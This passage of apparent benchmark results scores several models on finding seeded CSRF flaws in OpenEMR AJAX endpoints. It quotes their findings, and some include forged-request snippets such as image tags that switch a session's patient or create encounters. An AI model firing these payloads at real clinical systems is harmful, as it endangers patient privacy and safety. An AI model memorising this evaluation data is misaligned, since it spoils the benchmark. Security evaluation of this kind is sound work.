No CSRF protection is visible on this AJAX endpoint. The script is reachable via POST from `interface/patient_file/encounter/trend_form.php` (line 72) but no token is sent or verified. A malicious third-party page could submit a forged POST (with the victim's session cookie) to `library/ajax/graphs.php` for any patient id in the current session and read the response via... actually the response cannot be read cross-origin without CORS, but the request itself still executes queries on the victim's session. More importantly, combined with the identifier allowlist issue above, this endpoint is a convenient attack surface. Developer check: inspect the file for any CSRF token validation (e.g., `CsrfUtils::verifyCsrfToken`) — none is present. Fix direction: require and verify a CSRF token issued in `trend_form.php`.
```

## 50. 7.0: Forged request (CSRF)

- File: `library/ajax/graph_track_anything.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** found (file + kind). line 20

```
Missing CSRF protection Forged request (CSRF) $titleGraph       = json_decode($_POST['track'], true); The endpoint acts directly on POST data with no CSRF token check in the file; impact is limited because it only builds graph output, but a foreign page could post on behalf of a signed-in user.
```

**deepseek-t1:** found (file + kind). B1177-P1-R2, line 20-24

```
security $titleGraph       = json_decode($_POST['track'], true);
$the_date_array   = json_decode($_POST['dates'], true);
$the_value_array  = json_decode($_POST['values'], true);
$the_item_names   = json_decode($_POST['items'], true);
$the_checked_cols = json_decode($_POST['thecheckboxes'], true);

The code directly accesses `$_POST` parameters without any validation, sanitization, or authorization checks. An attacker can send arbitrary POST data, including malicious JSON payloads. The `json_decode` result is used in building a response that gets echoed back to the client — this could lead to reflected XSS if the data contains HTML/script content, or data injection. Additionally, there is no CSRF protection on this endpoint, so a malicious site could make a cross-origin request and potentially exploit this. The script relies on `require_once(dirname(__FILE__) . "/../../interface/globals.php")` which likely includes authentication checks, but that file is not shown; if it doesn't enforce authentication, this would be an unauthenticated endpoint. To verify, check `interface/globals.php` for authentication enforcement and test the endpoint with crafted POST requests.
```

**glm:** found (file + kind). B1177-P1-R1, line 17

```
security require_once(dirname(__FILE__) . "/../../interface/globals.php");

This AJAX endpoint includes the OpenEMR globals bootstrap but never authenticates or authorizes the caller. There is no call to any access-control function (e.g., the standard OpenEMR pattern of checking `$_SESSION['authUserID']` / an ACL check such as `AclMain::aclCheckCore(...)`, or at minimum verifying a session exists). Anyone who can reach this URL can POST data to it and get a response. In OpenEMR, `interface/globals.php` starts a session but does not by itself enforce that the user is logged in for library/ajax scripts; the standard pattern in sibling files (e.g., `library/ajax/track_anything_create.php` or other files in `library/ajax/`) is to call something like `AclMain::aclCheckCore('patients', 'med')` or check `$authLogin`/`exit` on missing session. Because this file processes POSTed data and echoes it back, an unauthenticated or unauthorized user can at minimum use it as a probe/CSRF-style endpoint, and depending on session state it may leak or process patient-related data. A developer can verify by logging out of OpenEMR (or opening a fresh incognito browser) and POSTing `thecheckboxes=[0]&dates=[1]&values=[1]&items=[0]&track={}` to this script's URL; if it returns JSON instead of a login redirect/403, authentication is missing. Cross-check with any other `library/ajax/*.php` file that does call an ACL check to see the expected pattern.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B828-P1-R1, line 20-24

```
security ```php
$titleGraph       = json_decode($_POST['track'], true);
$the_date_array   = json_decode($_POST['dates'], true);
$the_value_array  = json_decode($_POST['values'], true);
$the_item_names   = json_decode($_POST['items'], true);
$the_checked_cols = json_decode($_POST['thecheckboxes'], true);
```
This AJAX endpoint has no CSRF token check and no authorization check of its own; it relies entirely on the session established by interface/globals.php. Any authenticated OpenEMR page (or a crafted cross-site POST from an attacker's page while the user is logged in) can post arbitrary `track`, `dates`, `values`, `items`, and `thecheckboxes` JSON and get data echoed back as JSON. There is no verification that the posted data belongs to the current patient or that the user has permission to see it, so the endpoint can be abused as a generic data-echo/CSRF gadget. A developer can confirm by POSTing to this script with curl using only a valid session cookie and observing that the request succeeds without any token.
```

## 51. 7.0: Forged request (CSRF)

- File: `library/ajax/imm_autocomplete/search.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found

**deepseek-t1:** not found

**glm:** found (file + kind). B1179-P1-R1, line 22-35

```
security ```
require_once('../../../interface/globals.php');

if (!empty($_GET['term'])) {
```
The script includes globals.php but never performs any authentication or authorization check (no verifySessionCall, no check for a logged-in user, no CSRF token, no ACL check). Any unauthenticated visitor who can reach this URL can query the immunizations table. The immunizations table contains patient-linked clinical data (lot numbers, and potentially patient IDs depending on schema), so this is an unauthenticated information disclosure endpoint in a medical records system. A developer can verify by opening the script's URL in a fresh incognito browser session (not logged into OpenEMR) and confirming JSON results are returned.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** not found

## 52. 7.0: Forged request (CSRF)

- File: `library/ajax/left_nav_encounter_ajax.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** found (file + kind). line 45

```
State-changing GET request with no CSRF protection Forged request (CSRF)         sqlStatement( A GET request with createvisit set creates a new encounter and INSERTs into issue_encounter (lines 36-49) with no CSRF token check, so a forged link or image tag can create encounters and silently switch the user's active patient to the one tied to a chosen issue id.
```

**deepseek-t1:** not found

**glm:** found (file + kind). B1180-P1-R3, line 24

```
security ```php
$createvisit = !empty($_GET['createvisit']);
```
The endpoint performs state-changing actions (creates encounter rows, links issue_encounter, switches session patient) via GET with no CSRF token; a cross-site request or prefetching link scanner can create encounters for arbitrary patients. Verify by embedding `<img src="...left_nav_encounter_ajax.php?issue=1&createvisit=1">` on an external page while logged in and observing encounter creation.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** not found (no finding at all in this file)

## 53. 7.0: Forged request (CSRF)

- File: `library/ajax/left_nav_issues_ajax.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** not found

**glm:** found (file + kind). B1181-P1-R1, line 12

```
security require_once("../../interface/globals.php");

This AJAX endpoint includes only the global bootstrap and performs no visible authentication, authorization, or CSRF check before querying patient issue data (lists table) for $pid and echoing it. If interface/globals.php does not enforce a session check (file not provided, so I cannot confirm), any unauthenticated user could fetch another patient's issue list by manipulating the session/GET context. A developer can check by hand: request this endpoint in a fresh browser session with no login cookie and see whether patient data is returned; if it is, the missing authz is confirmed in this file's flow.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** not found (no finding at all in this file)

## 54. 7.0: Forged request (CSRF)

- File: `library/ajax/lists_touch.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 20

```
csrf Forged request (CSRF) setListTouch($_POST['patient_id'], $_POST['type']); This POST handler changes database state with no CSRF token check, so another site can trigger list "touch" writes for a logged-in user. (`setListTouch` uses bound parameters, so there is no SQL injection.)
```

**r1:glm:** found (file + kind). line 21

```
CSRF on state-changing request Forged request (CSRF)     setListTouch($_POST['patient_id'], $_POST['type']); The endpoint inserts a row into lists_touch based solely on POST parameters (patient_id, type) with no CSRF token check anywhere in the file. A third-party page could auto-submit a form to this URL for a signed-in user and write arbitrary pid/type rows into lists_touch.
```

**deepseek-t1:** not found

**glm:** not found

**deepseek-t1-asks1:** not found

**glm-asks1:** not found

## 55. 7.0: Forged request (CSRF)

- File: `library/ajax/log_print_action_ajax.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** found (file + kind). line 34

```
CSRF on state-changing request Forged request (CSRF) newEvent("print", $_SESSION['authUser'], $_SESSION['authProvider'], 1, $h2t->get_text()); The endpoint writes an audit-log entry built from $_POST['comments'] with no CSRF token check in the file. A third-party page could trigger forged "print" log entries for a signed-in user, polluting the audit trail.
```

**deepseek-t1:** found (file + kind). B1183-P1-R3, line 29-33

```
security $instance = new html2text($_POST['comments']);
$h2t = &$instance;
$h2t->width = 0;
$h2t->_convert(false);
newEvent("print", $_SESSION['authUser'], $_SESSION['authProvider'], 1, $h2t->get_text());
There is no authentication or authorization check in this AJAX handler. Any user could potentially call this endpoint and log events. The $_SESSION variables are used without checking if the user is authenticated, and there's no CSRF token validation.
```

**glm:** found (file + kind). B1183-P1-R3, line 26-34

```
security ```
require_once("../../interface/globals.php");
require_once("$srcdir/log.inc");
...
newEvent("print", $_SESSION['authUser'], $_SESSION['authProvider'], 1, $h2t->get_text());
```
The endpoint performs no explicit access control (no `authCheckSession`, CSRF token, or ACL check is visible in this file). Whether globals.php enforces authentication must be verified, but AJAX handlers like this historically rely on it; if `interface/globals.php` allows unauthenticated access (or if session checks are bypassable), any unauthenticated user can write arbitrary attacker-controlled content into the audit log via `newEvent()`, poisoning the tamper-evident audit trail of a medical records system. Additionally, there is no CSRF protection, so a third-party site can forge print-log entries on behalf of a logged-in clinician. Check by hand: request this URL from a browser with no session cookie and see whether it returns an auth redirect/error or processes the POST; inspect `interface/globals.php` for the session validation logic.
```

**deepseek-t1-asks1:** found (file + kind). B1339-P1-R1, line 29-34

```
security ```php
$instance = new html2text($_POST['comments']);
$h2t = &$instance;
$h2t->width = 0;
$h2t->_convert(false);

newEvent("print", $_SESSION['authUser'], $_SESSION['authProvider'], 1, $h2t->get_text());
```
The code directly uses `$_POST['comments']` without any sanitization or validation. This is an unauthenticated AJAX handler (no session check or CSRF token validation shown). An attacker could inject malicious content or potentially cause issues with the html2text library. Additionally, there's no CSRF protection, making this vulnerable to cross-site request forgery attacks. A developer should add input validation, sanitization, and CSRF token verification before processing the user input.
```

**glm-asks1:** found (file + kind). B1339-P1-R1, line 26-29

```
security ```php
require_once("../../interface/globals.php");
require_once("$srcdir/log.inc");

$instance = new html2text($_POST['comments']);
```
No CSRF token and no ACL check before writing an audit-log entry; any authenticated (or, depending on globals.php session handling, unauthenticated) user can POST arbitrary `comments` which are stored into the audit log via `newEvent`, allowing log forging/pollution of the medical record audit trail. Check by hand: send a cross-site POST to this endpoint with a logged-in session and confirm a forged "print" event appears in the audit log (view via the log viewer).
```

## 56. 7.0: Forged request (CSRF)

- File: `library/ajax/offsite_portal_ajax.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found (no finding at all in this file)

**deepseek-t1:** found (file + kind). B1184-P1-R3, line 32-53

```
security if ($_POST['action'] == 'check_file' && acl_check('admin', 'super')) {
There is no validation of the HTTP request method - this accepts POST but doesn't check for CSRF tokens or validate the origin. Additionally, the response echoes the value from the SOAP response without proper escaping in some paths (line 52 uses `text()` but the "OK" and error messages are not escaped consistently). The developer should add CSRF protection and ensure all output is consistently escaped.
```

**glm:** found (file + kind). B1184-P1-R1, line 32-53

```
security ```php
if ($_POST['action'] == 'check_file' && acl_check('admin', 'super')) {
```
The AJAX endpoint relies solely on `acl_check('admin','super')` for authorization and performs no CSRF token validation. A cross-site request forged by an authenticated admin (e.g., via a malicious page) will trigger the SOAP call to the offsite portal. Additionally, if acl_check is unavailable or globals.php fails to fully initialize the session, the check may be bypassed. A developer can verify by posting the action from a third-party page while logged in as an admin without a CSRF token and observing the request succeed.
```

**deepseek-t1-asks1:** not found (no finding at all in this file)

**glm-asks1:** found (file + kind). B833-P1-R1, line 32-53

```
security ```
if ($_POST['action'] == 'check_file' && acl_check('admin', 'super')) {
    $client = portal_connection();
    ...
    $response = $client->getPortalConnectionFiles($credentials);
```
Two problems: (1) `$credentials` is used at line 36 but never defined in this file - it presumably relies on a variable magically available from an include (portal_connectivity.php or globals), which is fragile and may send empty credentials; (2) there is no CSRF protection on this state-changing admin AJAX endpoint - any page an authenticated super-admin visits can trigger this SOAP call via a forged POST. Additionally, if `$response` is not set (both catch branches only set `$error_message`), line 45 accesses `$response['status']` on an undefined variable, causing a PHP notice and the `else` branch echoing `text(null)`. A developer can trigger a SoapFault (portal down) and observe the undefined-variable notice at line 45.
```

## 57. 7.0: Forged request (CSRF)

- File: `library/ajax/payment_ajax_jav.inc.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found (no finding at all in this file)

**deepseek-t1:** found (file + kind). B852-P1-R1, line 102-113

```
security ```php
$.ajax({
    type: "POST",
    url: "../../library/ajax/payment_ajax.php",
    dataType: "html",
    data: {
        ajax_mode: document.getElementById('ajax_mode').value,
        patient_code: Source=='patient' ? SourceObject.value : '',
        insurance_text_ajax: document.getElementById('type_code') ? document.getElementById('type_code').value : '',
        encounter_patient_code: Source=='encounter' ? document.getElementById('hidden_patient_code').value : '',
        submit_or_simple_type:SubmitOrSimple
    },
    // ...
});
```

What is wrong: The AJAX request sends user-controlled data to `payment_ajax.php` without any CSRF protection. If the application relies on session cookies for authentication, an attacker could potentially exploit this by tricking a user into submitting a request. The application should include a CSRF token in the AJAX request.

How to check: Review the application's overall CSRF protection strategy and ensure this AJAX endpoint is properly protected.

---
```

**glm:** found (file + kind). B1186-P1-R1, line 102-112

```
security $.ajax({
    type: "POST",
    url: "../../library/ajax/payment_ajax.php",
    dataType: "html",
    data: {
     ajax_mode: document.getElementById('ajax_mode').value,
     patient_code: Source=='patient' ? SourceObject.value : '',
    insurance_text_ajax: document.getElementById('type_code') ? document.getElementById('type_code').value : '',
    encounter_patient_code:Source=='encounter' ? document.getElementById('hidden_patient_code').value : '',
    submit_or_simple_type:SubmitOrSimple
   },
The request sends no CSRF token and no session check is visible client-side; the endpoint ../../library/ajax/payment_ajax.php (file not provided — needed to confirm server-side auth/CSRF handling) is queried with patient identifiers. If that endpoint lacks authentication/authorization checks, patient data could be enumerated. Developer can check by calling payment_ajax.php directly in a logged-out browser session or without the CSRF token and seeing whether it returns data.
```

**deepseek-t1-asks1:** found (file + kind). B1383-P1-R1, line 102-112

```
quality ```javascript
$.ajax({
	type: "POST",
	url: "../../library/ajax/payment_ajax.php",
	dataType: "html",
	data: {
	 ajax_mode: document.getElementById('ajax_mode').value,
	 patient_code: Source=='patient' ? SourceObject.value : '',
	insurance_text_ajax: document.getElementById('type_code') ? document.getElementById('type_code').value : '',
	encounter_patient_code:Source=='encounter' ? document.getElementById('hidden_patient_code').value : '',
	submit_or_simple_type:SubmitOrSimple
	},
```

The AJAX request doesn't include any CSRF protection token. This could allow cross-site request forgery attacks, where a malicious website could silently trigger these AJAX endpoints to query sensitive patient data. The developer should add CSRF token validation.
```

**glm-asks1:** not found

## 58. 7.0: Forged request (CSRF)

- File: `library/ajax/payment_ajax.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** found (file + kind). B1185-P1-R2, line 37

```
security ```php
function AjaxDropDownCode()
```
This function has no authentication or CSRF protection. While `interface/globals.php` is included, if the application relies on session cookies and doesn't implement CSRF tokens on AJAX endpoints, an attacker could potentially abuse this functionality by tricking a logged-in user into making unauthorized requests. This is a potential CSRF risk.

How to check: Review the application's CSRF protection pattern. If other AJAX endpoints include CSRF tokens, add one here. If not, note the risk.
```

**glm:** found (file + kind). B1185-P1-R1, line 30-34

```
security ```php
require_once("../../interface/globals.php");
if (isset($_REQUEST["ajax_mode"])) {
    AjaxDropDownCode();
}
```
This AJAX endpoint relies entirely on whatever authentication `interface/globals.php` enforces. No explicit CSRF token or session/ACL check is visible; the patient/insurance/encounter search endpoints return PHI (names, DOB, encounters) for any authenticated user without an apparent ACL check. Confirm what globals.php does (that file was not provided; it is needed to verify authentication, CSRF, and ACL enforcement for this endpoint).
```

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B834-P1-R1, line 30-34

```
security ```php
require_once("../../interface/globals.php");
if (isset($_REQUEST["ajax_mode"])) {
    AjaxDropDownCode();
}
```
The file only includes globals.php; authentication is enforced by globals.php (line 566-568 includes auth.inc unless `$ignoreAuth`), but there is no CSRF token check and no authorization check for the data returned (patient names, DOBs, encounters are returned to any authenticated user regardless of ACL/section permission). To verify: log in as a low-privilege user (e.g. front desk without billing rights) and call this endpoint directly; confirm patient/encounter data is returned. Need interface/login/auth.inc.php and library/acl.inc.php to confirm what auth/ACL checks are actually applied.
```

## 59. 7.0: Forged request (CSRF)

- File: `library/ajax/pharmacy_autocomplete/search.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found (no finding at all in this file)

**deepseek-t1:** not found

**glm:** found (file + kind). B1187-P1-R1, line 12-29

```
security ```php
require_once('../../../interface/globals.php');

if (isset($_GET['term'])) {
```
This is an AJAX endpoint that includes the application's globals (which normally enforce authentication/session checks), but the file itself performs no explicit authorization or CSRF check before querying the `erx_pharmacies` table and echoing results. If `interface/globals.php` does not enforce an authenticated session for this path (it cannot be verified from the files given), any unauthenticated visitor could enumerate pharmacy records. A developer can check this by requesting the URL directly in a logged-out browser session and seeing whether JSON data is returned.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** not found (no finding at all in this file)

## 60. 7.0: Forged request (CSRF)

- File: `library/ajax/plan_setting.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 20

```
missing CSRF protection / missing authorization on state change Forged request (CSRF) if ($_POST['plan'] && $_POST['type'] && $_POST['setting'] && $_POST['patient_id']) { This POST handler passes all request values to set_plan_activity_patient(), which INSERTs/UPDATEs the target patient's clinical_plans flags, with no CSRF token and no per-patient authorization check in the file, so a forged cross-site request from a victim's session can switch a patient's plan activities on/off.
```

**r1:glm:** found (file + kind). line 21

```
CSRF on state-changing endpoint Forged request (CSRF)     set_plan_activity_patient($_POST['plan'], $_POST['type'], $_POST['setting'], $_POST['patient_id']); The endpoint changes a patient's clinical plan settings via POST and never checks a CSRF token. A page the logged-in user visits can silently POST to it and switch plan activity for any patient.
```

**deepseek-t1:** found (file + kind). B1188-P1-R1, line 20-22

```
security if ($_POST['plan'] && $_POST['type'] && $_POST['setting'] && $_POST['patient_id']) {
    set_plan_activity_patient($_POST['plan'], $_POST['type'], $_POST['setting'], $_POST['patient_id']);
}
What is wrong: This PHP file accepts POST parameters without any CSRF protection or authentication checks. An attacker could craft a request to modify plan settings for any patient. The script doesn't validate that the user is authorized to change plan settings. This is a security vulnerability (CSRF and possibly authentication bypass). The developer should add CSRF tokens and verify user privileges before calling set_plan_activity_patient().
```

**glm:** found (file + kind). B1188-P1-R1, line 20-21

```
security ```
if ($_POST['plan'] && $_POST['type'] && $_POST['setting'] && $_POST['patient_id']) {
    set_plan_activity_patient($_POST['plan'], $_POST['type'], $_POST['setting'], $_POST['patient_id']);
}
```
This AJAX endpoint takes raw POST parameters and calls `set_plan_activity_patient()` without any authentication or authorization check. In OpenEMR, `interface/globals.php` normally sets up the session but does not itself enforce access control; there is no `acl_check()` (e.g., for the 'patients'/'med' ACO) and no CSRF token validation. Any authenticated low-privileged user (or, if the session is not established, any request that reaches this code) can toggle clinical plan activity for arbitrary patient IDs by posting `plan`, `type`, `setting`, and `patient_id`. Because `$_POST['type']` is concatenated into the SQL in `set_plan_activity_patient()` (see library/clinical_rules.php line 1389), this is also an injection vector unless `escape_sql_column_name` fully rejects unexpected values. A developer can verify by requesting this endpoint with a crafted POST while logged in as a user without rules permissions and observing the plan row change in `clinical_plans`.
```

**deepseek-t1-asks1:** found (file + kind). B1182-P1-R1, line 20

```
security ```
if ($_POST['plan'] && $_POST['type'] && $_POST['setting'] && $_POST['patient_id']) {
    set_plan_activity_patient($_POST['plan'], $_POST['type'], $_POST['setting'], $_POST['patient_id']);
}
```
No CSRF token validation. This endpoint via AJAX can be exploited through CSRF attacks - an attacker could trick an authenticated user into submitting a form that triggers this endpoint, potentially modifying patient plan settings without the user's knowledge. The code should include CSRF protection.
```

**glm-asks1:** found (file + kind). B1182-P1-R1, line 20-22

```
security if ($_POST['plan'] && $_POST['type'] && $_POST['setting'] && $_POST['patient_id']) {
    set_plan_activity_patient($_POST['plan'], $_POST['type'], $_POST['setting'], $_POST['patient_id']);
}
This AJAX endpoint performs a state-changing write (setting a patient's clinical plan activity) with no CSRF token check, no authorization check that the current user may modify this patient's data, and no validation of the input values. Any authenticated user (or an attacker riding a session via CSRF) can POST arbitrary plan, type, setting, and patient_id values and alter clinical reminder configuration for any patient. The 'setting' and 'type' values are passed through unchecked to set_plan_activity_patient, so unexpected values (not just 'on'/'off'/'default' and 'normal') may be persisted. A developer can confirm by logging in as a low-privilege user and POSTing directly to library/ajax/plan_setting.php with a different patient_id and observing the setting change in the database.
```

## 61. 7.0: Forged request (CSRF)

- File: `library/ajax/prescription_drugname_lookup.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found (no finding at all in this file)

**deepseek-t1:** not found

**glm:** found (file + kind). B1189-P1-R3, line 19-21

```
security require_once("../../interface/globals.php");
if (isset($_GET['term'])) {
This AJAX endpoint appears reachable by any authenticated (and possibly unauthenticated, depending on globals.php) user and performs a drug lookup with no CSRF token or authorization check specific to prescribing privileges. In an EHR, drug formulary data exposure is low sensitivity but the endpoint pattern (no session/ACL gate beyond globals) is a recurring injection point; verify by requesting the URL directly in a fresh browser session with no login and checking whether JSON is returned. Need to see interface/globals.php to confirm what authentication it enforces.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B837-P1-R1, line 19-33

```
security ```php
require_once("../../interface/globals.php");

if (isset($_GET['term'])) {
```
This AJAX endpoint includes `globals.php` but never sets `$ignoreAuth` before the include, so authentication is enforced via `auth.inc` (line 566-568 of globals.php) only if `$ignoreAuth` is false — which it is by default here, so auth is actually applied. However, there is no authorization check: any authenticated user (including low-privilege or portal users) can query the drug formulary. More importantly, the endpoint performs no CSRF protection and no access control tied to prescription-writing permissions. An attacker who is a valid but unauthorized user can enumerate the entire drug list (drug names and internal drug IDs) by scripted requests with different `term` prefixes (e.g., `term=a`, `term=b`, ...), which is an information-disclosure issue in a clinical system. A developer can verify by logging in as a user without pharmacy/prescription privileges and confirming the endpoint still returns results.
```

## 62. 7.0: Forged request (CSRF)

- File: `library/ajax/rule_setting.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 21

```
CSRF Forged request (CSRF) set_rule_activity_patient($_POST['rule'], $_POST['type'], $_POST['setting'], $_POST['patient_id']); State-changing POST endpoint with no visible CSRF token in the request; protection depends entirely on the session auth set up in globals.php.
```

**r1:glm:** found (file + kind). line 21

```
CSRF on state-changing endpoint Forged request (CSRF)     set_rule_activity_patient($_POST['rule'], $_POST['type'], $_POST['setting'], $_POST['patient_id']); The endpoint changes a patient's clinical rule settings via POST and never checks a CSRF token, so a page the logged-in user visits can silently toggle rule activity for any patient.
```

**deepseek-t1:** found (file + kind). B1190-P1-R3, line 20-21

```
security ```php
if ($_POST['rule'] && $_POST['type'] && $_POST['setting'] && $_POST['patient_id']) {
    set_rule_activity_patient($_POST['rule'], $_POST['type'], $_POST['setting'], $_POST['patient_id']);
}
```

This code directly uses POST parameters without any sanitization, validation, or CSRF protection. The `$_POST['rule']`, `$_POST['type']`, `$_POST['setting']`, and `$_POST['patient_id']` values are passed directly to `set_rule_activity_patient()`. There's no CSRF token check, no input validation, and no authentication verification. A malicious user could:
- Modify arbitrary patient rule settings
- Potentially inject SQL through unsanitized parameters
- Exploit CSRF vulnerabilities by tricking authenticated users

To check by hand: Review the `set_rule_activity_patient()` function in library/clinical_rules.php (lines 1521-1555) to see how the parameters are used. Note that line 1553 uses `add_escape_custom($type)` for column name concatenation, which could potentially be exploited if `$type` contains malicious input. Also verify that this endpoint has proper CSRF protection and authentication checks elsewhere in the application.
```

**glm:** found (file + kind). B1190-P1-R1, line 20-21

```
security ```
if ($_POST['rule'] && $_POST['type'] && $_POST['setting'] && $_POST['patient_id']) {
    set_rule_activity_patient($_POST['rule'], $_POST['type'], $_POST['setting'], $_POST['patient_id']);
}
```
This AJAX endpoint takes `rule`, `type`, `setting`, and `patient_id` directly from POST and passes them to `set_rule_activity_patient()` with no CSRF token check and no validation that `patient_id` belongs to the current user or that the caller is authorized to modify that patient's rules. `interface/globals.php` is included, which in this version of OpenEMR may not enforce authentication/CSRF for ajax scripts. An attacker (or a malicious page the user visits) can flip clinical rule flags on any patient, altering which clinical decision alerts fire for that patient - a patient-safety issue as well as an access-control issue. Check by hand: open the page in a browser while logged in, view the form/ajax call, then replay the POST from another tab/site without the CSRF/session token and see if it succeeds; also try a `patient_id` of a patient not assigned to you.
```

**deepseek-t1-asks1:** found (file + kind). B1183-P1-R1, line 16-21

```
security require_once(dirname(__FILE__) . "/../../interface/globals.php");
require_once(dirname(__FILE__) . "/../clinical_rules.php");

//set the rule setting for patient (ensure all variables exist)
if ($_POST['rule'] && $_POST['type'] && $_POST['setting'] && $_POST['patient_id']) {
    set_rule_activity_patient($_POST['rule'], $_POST['type'], $_POST['setting'], $_POST['patient_id']);
}
The file does not include CSRF token validation. An attacker could craft a malicious page that sends POST requests to this endpoint. The script should include a CSRF token check (e.g., verifying the `csrf_token` parameter against the session token) to prevent cross-site request forgery attacks.
```

**glm-asks1:** found (file + kind). B1183-P1-R1, line 20-22

```
security if ($_POST['rule'] && $_POST['type'] && $_POST['setting'] && $_POST['patient_id']) {
    set_rule_activity_patient($_POST['rule'], $_POST['type'], $_POST['setting'], $_POST['patient_id']);
}
This AJAX endpoint performs no authentication or authorization check of its own beyond whatever globals.php does, and it does not verify a CSRF token. Any authenticated user (and possibly an unauthenticated attacker if globals.php's session enforcement is bypassed or misconfigured) can POST arbitrary rule/type/setting/patient_id values and change clinical reminder settings for any patient. Worse, the values are passed straight into set_rule_activity_patient() without validation: 'rule' is an attacker-controlled identifier, 'patient_id' is an attacker-controlled patient number (allowing tampering with other patients' data, i.e., broken access control / IDOR), and 'type'/'setting' are unchecked strings that may flow into SQL inside clinical_rules.php. A developer can verify by curl-ing this endpoint with a valid session cookie but no CSRF token, and with a patient_id belonging to a different patient, and observing that the setting is written. To fully confirm the SQL-injection angle, review set_rule_activity_patient() in library/clinical_rules.php (not provided; needed to see how these POST values are interpolated into queries).
```

## 63. 7.0: Forged request (CSRF)

- File: `library/ajax/set_pt.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 15

```
CSRF Forged request (CSRF) if ($_GET["set_pid"] && $_GET["set_pid"] != $_SESSION["pid"]) { State-changing request performed via a plain GET parameter with no CSRF token, so a link or image can switch the session to an arbitrary patient.
```

**r1:glm:** found (file + kind). line 16

```
CSRF on state-changing request Forged request (CSRF) setpid($_GET["set_pid"]); A state-changing GET request (switches the logged-in user's active patient) with no CSRF token. An attacker embeds <img src=".../library/ajax/set_pt.php?set_pid=5"> on any site a clinician visits and silently repoints their session at a chosen patient.
```

**deepseek-t1:** found (file + kind). B1191-P1-R2, line 15

```
security ```php
if ($_GET["set_pid"] && $_GET["set_pid"] != $_SESSION["pid"]) {
    setpid($_GET["set_pid"]);
}
```

The code directly accesses `$_GET["set_pid"]` without any authentication, authorization, or CSRF protection. Any unauthenticated user who can reach this endpoint can arbitrarily change the patient ID session variable, potentially accessing or modifying another patient's data. The `setpid()` function only validates that the value is numeric, but does not verify that the current user has permission to view the selected patient. This is a broken access control vulnerability.

A developer can check this by: verifying that the script requires authentication (checking if `require_once("../../interface/globals.php")` includes any session validation), examining whether there is any authorization check to confirm the user can access the specified patient ID, and confirming whether CSRF tokens are validated. If the script is accessible without authentication or without checking that the user has appropriate patient access permissions, this represents a critical security flaw.

---
```

**glm:** found (file + kind). B1191-P1-R1, line 15

```
security if ($_GET["set_pid"] && $_GET["set_pid"] != $_SESSION["pid"]) {
This AJAX endpoint calls setpid() with an attacker-supplied GET parameter without verifying any CSRF token or that the request is authorized to view that patient. Any authenticated (or, if globals.php does not enforce authentication for this path, even unauthenticated) user can switch the session's patient id to an arbitrary pid, which typically unlocks that patient's demographic and clinical data in subsequent pages. A developer can confirm by logging in as a low-privilege user and requesting set_pt.php?set_pid=<some other patient's pid> with no token and observing that the session pid changes.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B839-P1-R1, line 15-17

```
security ```
if ($_GET["set_pid"] && $_GET["set_pid"] != $_SESSION["pid"]) {
    setpid($_GET["set_pid"]);
}
```
This AJAX endpoint lets any authenticated (and, if auth is bypassed via portal flags, unauthenticated) caller switch the active patient in the session to an arbitrary ID with no authorization check that the user may access that patient, and no CSRF token. Because it is a state-changing GET request, a cross-site `<img src=".../set_pt.php?set_pid=123">` or link can silently retarget a logged-in clinician's session to a different patient; subsequent screens then operate on the wrong chart — both a privacy breach (IDOR) and a patient-safety hazard (wrong-patient documentation/orders). The implementation of `setpid()` lives in `library/pid.inc.php`, which was not provided — needed to confirm whether it performs any permission validation.

How to check by hand: as a user with access to only one patient, call `library/ajax/set_pt.php?set_pid=<other patient id>` and then load a chart page; confirm the session now points at the other patient. Then attempt the same from a different origin (no CSRF token) to confirm the CSRF gap.
```

## 64. 7.0: Forged request (CSRF)

- File: `library/ajax/status_report.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found

**deepseek-t1:** not found

**glm:** not found

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B840-P1-R1, line 25-26

```
quality ```
require_once(dirname(__FILE__) . "/../../interface/globals.php");
require_once(dirname(__FILE__) . "/../report_database.inc");
```
The endpoint performs no CSRF protection: any external site can cause a logged-in admin's browser to POST `status_report_id` values and read the responses only if the response is readable cross-origin, which it is not by default (SOP). However, the request itself still triggers server-side state/report generation for arbitrary ids, which can be abused for CSRF-driven enumeration or resource exhaustion. Low severity because impact is limited without reading the response. A developer can check by crafting a cross-site form POST to this endpoint and observing that it executes with the victim's session.
```

## 65. 7.0: Forged request (CSRF)

- File: `library/ajax/turnoff_birthday_alert.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 17

```
